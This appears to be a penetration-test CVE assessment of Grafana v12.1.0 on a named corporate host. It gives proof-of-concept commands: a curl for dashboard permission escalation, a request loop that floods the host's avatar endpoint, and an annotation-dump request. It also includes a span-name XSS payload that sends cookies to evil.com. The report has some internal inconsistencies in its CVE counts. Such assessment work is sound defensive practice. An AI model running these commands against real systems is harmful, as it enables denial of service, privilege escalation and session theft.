# Grafana v12.1.0 - Known CVE Analysis

**Target Version:** 12.1.0
**Latest Available:** 12.4.1
**Analysis Date:** 2026-03-21

---

## CVEs That ACTIVELY Affect Grafana v12.1.0 (6 Total)

> **UPDATE:** Agent deep analysis identified 2 additional CVEs not in initial report:
> CVE-2026-21721 (CVSS 8.1 HIGH) and CVE-2025-6023 bypass affecting 12.1.0-12.1.1

### CVE-2026-21721 — Cross-Dashboard Privilege Escalation (NEW!)
| Field | Value |
|-------|-------|
| **Severity** | **HIGH — CVSS 8.1** |
| **Type** | Incorrect Authorization — Permission Management Scope Bypass |
| **Affected** | 12.1.0 — 12.1.4 |
| **Fixed In** | 12.1.5+security-01 |
| **Auth Required** | Yes (any user with dashboard admin/permission rights) |

**Description:** An authenticated user who has permission management rights on **any single dashboard** can edit permissions of **ANY other dashboard** in the organization. This completely breaks dashboard-level access control.

**Attack Scenario:**
1. Attacker has admin permissions on Dashboard A (their own)
2. Attacker sends API request to modify permissions of Dashboard B (restricted)
3. Authorization check only verifies the user has permission management rights *somewhere*, not on the *specific* dashboard
4. Attacker grants themselves admin access to Dashboard B

**PoC:**
```bash
# User has admin on dashboard-uid-A, targets dashboard-uid-B
curl -X POST "https://grafana.example.com/api/dashboards/uid/SENSITIVE-DASHBOARD-UID/permissions" \
  -H "Authorization: Bearer <user-token>" \
  -H "Content-Type: application/json" \
  -d '{
    "items": [
      {"userId": <attacker-id>, "permission": 4}
    ]
  }'
```

**Impact:** Complete dashboard access control bypass. Any user with admin rights on even one dashboard can escalate to admin on ALL dashboards.

---

### CVE-2025-6023 — XSS via Open Redirect (Bypass affects 12.1.0!)
| Field | Value |
|-------|-------|
| **Severity** | **HIGH — CVSS 7.6** |
| **Type** | Cross-Site Scripting + Open Redirect |
| **Affected** | 12.1.0 — 12.1.1 (bypass of original fix) |
| **Fixed In** | 12.1.2 |
| **Auth Required** | NO (if anonymous access enabled) |

**Description:** Original fix was in 12.0.2+security-01, but a **bypass was discovered** affecting 12.1.0-12.1.1. Double-encoded path traversal in redirect endpoint forces victim's browser to external URL. Crafted plugin manifest injects arbitrary JavaScript in Grafana origin context. If Image Renderer plugin is installed, can escalate to full read SSRF.

**Impact:** Session hijacking, account takeover, SSRF chain. Grafana Cloud was also affected because their CSP lacked `connect-src`.

---

### CVE-2026-21720 — Unauthenticated DoS via Avatar Cache
| Field | Value |
|-------|-------|
| **Severity** | HIGH — CVSS 7.5 |
| **Type** | Denial of Service (Resource Exhaustion) |
| **Affected** | 12.1.0 — 12.1.4 |
| **Fixed In** | 12.1.5+security-01 |
| **Auth Required** | **NO** |

**Description:** Every uncached `/avatar/:hash` request spawns a goroutine. The worker queue has only 10 slots. When backed up, handlers time out after 3s but **goroutines block forever**. Sustained traffic with random hashes causes linear goroutine growth → memory exhaustion → Grafana crash.

**PoC:**
```bash
# Send rapid requests with random hashes to exhaust goroutines
for i in $(seq 1 10000); do
  curl -s "https://grafana.svc.cps.t-systems.net/avatar/$(openssl rand -hex 16)" &
done
```

**Impact:** Complete Grafana service denial. No authentication required. Confirmed vulnerable on target.

**Note:** Bu bulgu bizim VULN-001 (/metrics disclosure) analizi sırasında gördüğümüz goroutine sayısı (273) ile de uyumlu — goroutine leak'i bu CVE ile ilişkili olabilir.

---

### CVE-2025-41117 — XSS in Explore Traces Stack Trace
| Field | Value |
|-------|-------|
| **Severity** | MEDIUM — CVSS 6.8 |
| **Type** | Cross-Site Scripting (XSS) |
| **Affected** | 12.1.x (ALL versions) |
| **Fixed In** | 12.2.4+security-01 |
| **Auth Required** | Yes (Viewer+ with Explore access) |

**Description:** Stack traces in Explore Traces view are rendered as **raw HTML**. A malicious trace span name or attribute containing JavaScript will execute in the victim's browser. Only datasources using Jaeger HTTP API are affected — Jaeger gRPC and Tempo are NOT affected.

**Attack Scenario:**
1. Attacker controls a service instrumented with OpenTelemetry/Jaeger
2. Service generates traces with span names containing XSS payload:
   ```
   spanName: '<img src=x onerror="fetch(`https://evil.com/steal?c=`+document.cookie)">'
   ```
3. Victim views trace in Grafana Explore → JavaScript executes
4. Session cookie/token stolen

**Impact:** Account takeover via session theft. Affects any organization using Jaeger HTTP API datasource.

---

### CVE-2026-21722 — Public Dashboard Annotation Timerange Bypass
| Field | Value |
|-------|-------|
| **Severity** | MEDIUM — CVSS 5.3 |
| **Type** | Information Disclosure |
| **Affected** | 12.1.0 — 12.1.5 |
| **Fixed In** | 12.1.6+security-01 |
| **Auth Required** | **NO** (public dashboard) |

**Description:** Public dashboards with annotations enabled do NOT limit annotation queries to the locked timerange. An attacker can read the **entire annotation history** — potentially years of data — even outside the dashboard's visible timerange.

**Attack Vector:**
```bash
# Query public dashboard annotations with extended timerange
curl "https://grafana.svc.cps.t-systems.net/api/public/dashboards/<accessToken>/annotations?from=0&to=9999999999999"
```

**Impact:** Historical data exposure via public dashboards. Since `publicDashboardsEnabled: true` on target, this is directly exploitable.

---

### CVE-2026-21725 — TOCTOU Authorization Bypass in Datasource Deletion
| Field | Value |
|-------|-------|
| **Severity** | LOW — CVSS 2.6 |
| **Type** | Authorization Bypass (TOCTOU Race Condition) |
| **Affected** | ALL versions < 12.4.1 |
| **Fixed In** | 12.4.1 |
| **Auth Required** | Yes (requires prior admin access) |

**Description:** Time-of-create-to-time-of-use vulnerability: when a datasource is deleted and recreated with the same UID within 30 seconds on the same pod, the previously-deleted datasource's cached permissions allow a second deletion without proper authorization.

**Conditions:** Very stringent — prior admin access, 30s window, same pod, same UID. Low practical impact.

---

### CVE-2025-41115 — SCIM Privilege Escalation (Enterprise Only)
| Field | Value |
|-------|-------|
| **Severity** | CRITICAL — CVSS 10.0 |
| **Type** | Privilege Escalation / User Impersonation |
| **Affected** | Enterprise 12.1.0 — 12.1.3 |
| **Fixed In** | Enterprise 12.1.4 |
| **Auth Required** | SCIM client access |

**Description:** SCIM provisioning with numeric `externalIds` can override internal user IDs, enabling full admin impersonation. Requires `enableSCIM=true` and `user_sync_enabled=true`.

**Target'a Etkisi:** Target Open Source edition kullanıyor → **Bu CVE ETKİLEMEZ**. Sadece Enterprise edition'da geçerli.

---

## CVEs Fixed BEFORE v12.1.0 (Not Vulnerable)

Bu CVE'ler v12.0.x ve öncesinde düzeltilmiş, v12.1.0 etkilenmez:

| CVE | Severity | Type | Fixed Before |
|-----|----------|------|-------------|
| CVE-2025-6023 | HIGH (7.6) | XSS via Open Redirect | 12.0.2+security-01 |
| CVE-2025-6197 | MEDIUM (4.2) | Open Redirect (Org Switch) | 12.0.2+security-01 |
| CVE-2025-4123 | HIGH (8.2) | XSS ("Grafana Ghost") | 12.0.1 |
| CVE-2025-3580 | MEDIUM | Org Admin Deletion Logic | 12.0.1 |
| CVE-2025-3260 | HIGH (8.3) | Dashboard API Auth Bypass | Pre-12.0 |
| CVE-2025-3454 | MEDIUM (5.0) | DS Proxy Auth Bypass (/) | Pre-12.0 |
| CVE-2025-2703 | MEDIUM (6.8) | DOM XSS in XY Chart | Pre-12.0 |

---

## Risk Matrix — Grafana v12.1.0

| CVE | CVSS | Auth? | Exploitable? | Impact |
|-----|------|-------|-------------|--------|
| CVE-2026-21721 | **8.1** | Dashboard admin | **YES** | Full dashboard permission takeover |
| CVE-2025-6023 | **7.6** | **NO** (anon) | **YES** (bypass in 12.1.0) | XSS + Account takeover + SSRF chain |
| CVE-2026-21720 | 7.5 | **NO** | **YES — CONFIRMED** | Complete service denial |
| CVE-2025-41117 | 6.8 | Viewer | Conditional (Jaeger HTTP) | Account takeover via XSS |
| CVE-2026-21722 | 5.3 | **NO** | **YES — publicDashboards enabled** | Historical data exposure |
| CVE-2026-21725 | 2.6 | Admin | Unlikely (race condition) | DS deletion |

---

## Combined Vulnerability Count

### Known CVEs (v12.1.0 specific): 6
### Source Code Analysis Findings: 17

**Total Unique Vulnerabilities: 23**

| Category | Count |
|----------|-------|
| CRITICAL | 3 (SSRF x2, Metrics Disclosure) |
| HIGH | 9 (Privilege Escalation CVE, XSS Bypass CVE, DoS CVE, Open Redirect, Snapshot, Auth Bypass, Credential Leak, Invite, Render) |
| MEDIUM | 7 (XSS CVE, Annotation Timerange CVE, Stored XSS, SQL Injection, Timing, Rate Limit, Session Fixation) |
| LOW | 4 (TOCTOU CVE, CSP, Fingerprinting, Outdated) |

---

## Immediate Action Required

### 1. UPGRADE TO v12.4.1 (URGENT)
Fixes ALL 4 known CVEs affecting v12.1.0.

### 2. MITIGATE CVE-2026-21720 NOW
Until upgrade, add reverse proxy rate limiting on `/avatar/*`:
```nginx
location /avatar/ {
    limit_req zone=avatar burst=5 nodelay;
    proxy_pass http://grafana:3000;
}
```

### 3. RESTRICT /metrics ENDPOINT
```nginx
location /metrics {
    allow 10.0.0.0/8;  # internal monitoring only
    deny all;
    proxy_pass http://grafana:3000;
}
```

### 4. DISABLE PUBLIC DASHBOARDS (if not needed)
Mitigates CVE-2026-21722:
```ini
[feature_toggles]
publicDashboards = false
```

---

## Related Plugin Vulnerability

### CVE-2025-11539 — Grafana Image Renderer RCE (CRITICAL — CVSS 9.9)
| Field | Value |
|-------|-------|
| **Severity** | CRITICAL — CVSS 9.9 |
| **Type** | Arbitrary Code Execution via File Write |
| **Affected** | grafana-image-renderer 1.0.0 — 4.0.16 |
| **Fixed In** | grafana-image-renderer 4.0.17 |

**Description:** The `/render/csv` endpoint lacks `filePath` validation. An attacker can write a malicious `.so` file that gets loaded by Chromium, achieving RCE. Requires knowing the auth token (default: `authToken`) and network access to the renderer service.

**Impact:** If Image Renderer plugin is installed on the target, this is a **Remote Code Execution** vulnerability. Should be checked immediately.

---

## References

- [CVE-2026-21720 Advisory](https://grafana.com/security/security-advisories/cve-2026-21720/)
- [CVE-2025-41117 Advisory](https://grafana.com/security/security-advisories/cve-2025-41117/)
- [CVE-2026-21722 Advisory](https://grafana.com/security/security-advisories/cve-2026-21722/)
- [CVE-2026-21725 Advisory](https://grafana.com/security/security-advisories/cve-2026-21725/)
- [CVE-2025-41115 Blog](https://grafana.com/blog/grafana-enterprise-security-update-critical-severity-security-fix-for-cve-2025-41115/)
- [Grafana Security Advisories](https://grafana.com/security/security-advisories/)
- [Grafana GitHub Security](https://github.com/grafana/grafana/security/advisories)
